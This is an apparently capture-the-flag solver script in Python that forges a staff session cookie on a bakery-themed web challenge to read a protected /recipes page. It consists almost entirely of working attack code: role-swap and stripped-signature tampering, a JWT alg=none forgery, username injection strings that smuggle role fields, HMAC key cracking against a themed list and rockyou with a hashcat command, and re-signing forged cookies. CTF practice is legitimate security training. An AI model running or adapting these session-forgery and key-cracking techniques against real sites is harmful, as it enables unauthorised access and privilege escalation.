#!/usr/bin/env python3
"""
Crusty Crumb – forge a staff session and read /recipes.

  python3 bakery_solve.py https://TARGET/ [-w /usr/share/wordlists/rockyou.txt]

Phases
  1. log in as a customer, show cookie + decoded form
  2. no-key bugs: role swap w/ old sig, stripped sig, username injection
  3. crack the HMAC-SHA256 key (themed list + optional wordlist)
  4. re-sign with staff/admin/... roles and fetch /recipes
"""
import argparse, base64, hashlib, hmac, itertools, json, re, sys
import requests

FLAG = re.compile(r"ctf7\{[^}]{1,200}\}|[A-Za-z0-9_]{2,12}\{[^}\s]{4,200}\}")
ROLES = ["staff", "admin", "baker", "employee", "chef", "owner", "manager", "head_baker", "root"]
SEPS = [".", "|", "--", ":", "$", "~", "!"]


# ----------------------------------------------------------- helpers
def b64d(s):
    s = s.strip()
    for f in (base64.urlsafe_b64decode, base64.b64decode):
        try:
            return f(s + "=" * (-len(s) % 4))
        except Exception:
            pass
    return None


def b64e(b, url, pad):
    e = (base64.urlsafe_b64encode if url else base64.b64encode)(b).decode()
    return e if pad else e.rstrip("=")


def printable(b):
    return b is not None and len(b) > 0 and all(32 <= c < 127 or c in (9, 10, 13) for c in b)


def sig_forms(key, msg):
    d = hmac.new(key, msg, hashlib.sha256).digest()
    return {"hex": d.hex(), "HEX": d.hex().upper(),
            "b64u": b64e(d, True, False), "b64u=": b64e(d, True, True),
            "b64": b64e(d, False, False), "b64=": b64e(d, False, True)}


def sig_encoding(sig):
    if re.fullmatch(r"[0-9a-f]{64}", sig): return "hex"
    if re.fullmatch(r"[0-9A-F]{64}", sig): return "HEX"
    raw = b64d(sig)
    if raw and len(raw) == 32:
        url = "-" in sig or "_" in sig
        pad = sig.endswith("=")
        return ("b64u" if url else "b64") + ("=" if pad else "")
    return None


class Fmt:
    """Describes how a cookie value is built so we can rebuild it."""
    def __init__(s, **kw): s.__dict__.update(kw)

    def build(s, payload_text, key=None, keep_sig=None):
        p = payload_text.encode()
        if s.kind == "jwt":
            body = b64e(p, True, False)
            signing = (s.header_b64 + "." + body).encode()
            sig = keep_sig if key is None else sig_forms(key, signing)["b64u"]
            return f"{s.header_b64}.{body}.{sig}"
        left = b64e(p, s.url, s.pad) if s.payload_b64 else payload_text
        msg = left.encode() if s.sign_over == "left" else p
        sig = keep_sig if key is None else sig_forms(key, msg)[s.sig_enc]
        inner = f"{left}{s.sep}{sig}"
        return b64e(inner.encode(), s.outer_url, s.outer_pad) if s.outer_b64 else inner


def analyse(value):
    """Return list of (Fmt, payload_text, sig, signing_msg_candidates)."""
    out = []
    v = requests.utils.unquote(value).strip('"')
    # JWT
    parts = v.split(".")
    if len(parts) == 3 and v.startswith("eyJ"):
        hdr, body = b64d(parts[0]), b64d(parts[1])
        if hdr and body:
            f = Fmt(kind="jwt", header_b64=parts[0])
            out.append((f, body.decode(errors="replace"), parts[2],
                        [(parts[0] + "." + parts[1]).encode()]))
    layers = [(v, False, False, False)]
    dv = b64d(v)
    if printable(dv) and len(v) > 20:
        layers.append((dv.decode(), True, "-" in v or "_" in v, v.endswith("=")))
    for inner, ob64, ourl, opad in layers:
        for sep in SEPS:
            if sep not in inner:
                continue
            left, sig = inner.rsplit(sep, 1)
            enc = sig_encoding(sig)
            if not enc:
                continue
            dl = b64d(left)
            if printable(dl) and len(left) >= 8 and not re.fullmatch(r"[0-9a-f]+", left):
                f = Fmt(kind="std", sep=sep, sig_enc=enc, payload_b64=True,
                        url="-" in left or "_" in left, pad=left.endswith("="),
                        outer_b64=ob64, outer_url=ourl, outer_pad=opad, sign_over="left")
                out.append((f, dl.decode(), sig, [left.encode(), dl]))
            f = Fmt(kind="std", sep=sep, sig_enc=enc, payload_b64=False, url=False, pad=False,
                    outer_b64=ob64, outer_url=ourl, outer_pad=opad, sign_over="left")
            out.append((f, left, sig, [left.encode()]))
    return out


def set_role(payload, role):
    """Rewrite the role/admin field inside payload text (JSON or k=v)."""
    variants = []
    try:
        j = json.loads(payload)
        if isinstance(j, dict):
            for k in list(j):
                if isinstance(j[k], str) and j[k].lower() in ("customer", "user", "guest"):
                    jj = dict(j); jj[k] = role; variants.append(json.dumps(jj, separators=(",", ":")))
                    variants.append(json.dumps(jj))
                if isinstance(j[k], bool) or k.lower() in ("admin", "is_admin", "staff", "is_staff"):
                    jj = dict(j); jj[k] = True; variants.append(json.dumps(jj, separators=(",", ":")))
            if not variants:
                jj = dict(j); jj["role"] = role; variants.append(json.dumps(jj, separators=(",", ":")))
            return list(dict.fromkeys(variants))
    except Exception:
        pass
    for old in ("customer", "Customer", "CUSTOMER", "user", "guest"):
        if old in payload:
            variants.append(payload.replace(old, role))
    variants.append(re.sub(r"(?i)(admin|is_admin|staff)=(0|false|no)", r"\1=1", payload))
    return [v for v in dict.fromkeys(variants) if v != payload] or [payload + f"&role={role}", payload + f";role={role}", payload + f"|role={role}"]


# ----------------------------------------------------------- HTTP
def login(base, user, pw="x"):
    s = requests.Session()
    s.verify = True
    r = s.post(base + "/login", data={"user": user, "pass": pw}, allow_redirects=False, timeout=15)
    return s, r


def try_recipes(base, name, value, label):
    r = requests.get(base + "/recipes", cookies={name: value}, timeout=15, allow_redirects=False)
    m = FLAG.search(r.text)
    ok = r.status_code == 200 and not re.search(r"(?i)staff only|forbidden|not allowed|denied|customer", r.text[:2000])
    if m or ok:
        print(f"\n[+] SUCCESS via {label}\n    cookie {name}={value}\n    status {r.status_code}")
        print(r.text[:3000])
        if m:
            print("\n[+] FLAG:", m.group())
        sys.exit(0)
    return r


# ----------------------------------------------------------- wordlist
def themed():
    base = ["crusty", "crumb", "crustycrumb", "crusty_crumb", "crusty-crumb", "CrustyCrumb", "Crusty_Crumb",
            "bakery", "crustycrumbbakery", "bake", "baker", "bread", "oven", "recipe", "recipes", "secret",
            "cookie", "cookies", "session", "hmac", "key", "staff", "admin", "flour", "dough", "sourdough",
            "croissant", "baguette", "muffin", "cake", "pie", "crust", "crumbs", "tamperproof", "tamper-proof",
            "changeme", "password", "supersecret", "secretkey", "secret_key", "dev", "test", "1997"]
    out = set(base)
    for a, b in itertools.product(base, repeat=2):
        for s in ("", "_", "-", " "):
            out.add(a + s + b)
    for w in list(out):
        for suf in ("1997", "_1997", "-1997", "97", "!", "123", "2024", "2025", "2026"):
            out.add(w + suf)
        out.add(w.upper()); out.add(w.capitalize())
    return out


def crack(cands_msgs, sig, enc, wordlist):
    def gen():
        yield from themed()
        if wordlist:
            with open(wordlist, "rb") as f:
                for line in f:
                    yield line.rstrip(b"\r\n").decode("latin-1")
    for n, w in enumerate(gen()):
        k = w.encode("latin-1", "ignore")
        for msg in cands_msgs:
            if sig_forms(k, msg)[enc] == sig:
                return k, msg
        if n and n % 1_000_000 == 0:
            print(f"    ... {n:,} tried", flush=True)
    return None, None


# ----------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("-w", "--wordlist", help="e.g. /usr/share/wordlists/rockyou.txt")
    ap.add_argument("-k", "--key", help="known HMAC key (skip cracking)")
    a = ap.parse_args()
    base = a.url.rstrip("/")

    s, r = login(base, "alice")
    if not s.cookies:
        sys.exit(f"[-] no cookie set by /login (status {r.status_code}). Headers:\n{r.headers}")
    name, value = next(iter(s.cookies.items()))
    print(f"[*] cookie {name} = {value}")
    print(f"[*] /recipes as customer: {s.get(base + '/recipes', timeout=15).status_code}")

    fmts = analyse(value)
    if not fmts:
        print("[!] could not parse cookie format; decoded:", b64d(requests.utils.unquote(value)))
    for f, payload, sig, _ in fmts:
        print(f"[*] format: {f.__dict__}\n    payload: {payload!r}\n    sig: {sig}")

    # ---- phase 2: no-key bugs
    print("\n[*] phase 2: logic bugs")
    for f, payload, sig, _ in fmts:
        for role in ROLES:
            for p in set_role(payload, role):
                try_recipes(base, name, f.build(p, keep_sig=sig), f"role swap keep-sig ({role})")
                if f.kind == "jwt":
                    h0 = b64e(b'{"alg":"none","typ":"JWT"}', True, False)
                    try_recipes(base, name, f"{h0}.{b64e(p.encode(), True, False)}.", "jwt alg=none")
                else:
                    full = f.build(p, keep_sig="")
                    for v in {full, full[:-len(f.sep)] if full.endswith(f.sep) else full}:
                        try_recipes(base, name, v, f"stripped sig ({role})")
    for role in ROLES[:3]:
        for u in [f"a;role={role}", f"a|role={role}", f"a&role={role}", f'a","role":"{role}',
                  f"a\nrole={role}", f"a:{role}", role, f"a;role={role};x="]:
            ss, _ = login(base, u)
            for n2, v2 in ss.cookies.items():
                try_recipes(base, n2, v2, f"username injection {u!r}")

    # ---- phase 3: crack key
    print("\n[*] phase 3: cracking HMAC key")
    key = a.key.encode() if a.key else None
    fmt_hit = None
    for f, payload, sig, msgs in fmts:
        enc = "b64u" if f.kind == "jwt" else f.sig_enc
        if key:
            for m in msgs:
                if sig_forms(key, m)[enc] == sig:
                    fmt_hit = (f, payload, m)
        else:
            k, m = crack(msgs, sig, enc, a.wordlist)
            if k:
                key, fmt_hit = k, (f, payload, m)
        if fmt_hit:
            if f.kind != "jwt":
                f.sign_over = "left" if m == msgs[0] else "payload"
            break
    if not key or not fmt_hit:
        print("[-] key not found. Re-run with -w /usr/share/wordlists/rockyou.txt, or crack with hashcat:")
        for f, payload, sig, msgs in fmts[:1]:
            hx = sig if re.fullmatch(r"[0-9a-fA-F]{64}", sig) else b64d(sig).hex()
            print(f"    echo '{hx}:{msgs[0].decode(errors='replace')}' > h.txt; hashcat -m 1450 h.txt rockyou.txt")
        sys.exit(1)
    print(f"[+] HMAC key = {key!r}")

    # ---- phase 4: forge
    f, payload, _ = fmt_hit
    for role in ROLES:
        for p in set_role(payload, role):
            v = f.build(p, key=key)
            print(f"    trying {p!r}")
            try_recipes(base, name, v, f"forged ({role})")
    print("[-] forged cookies rejected; payload field names may differ — edit set_role() / ROLES.")


if __name__ == "__main__":
    main()
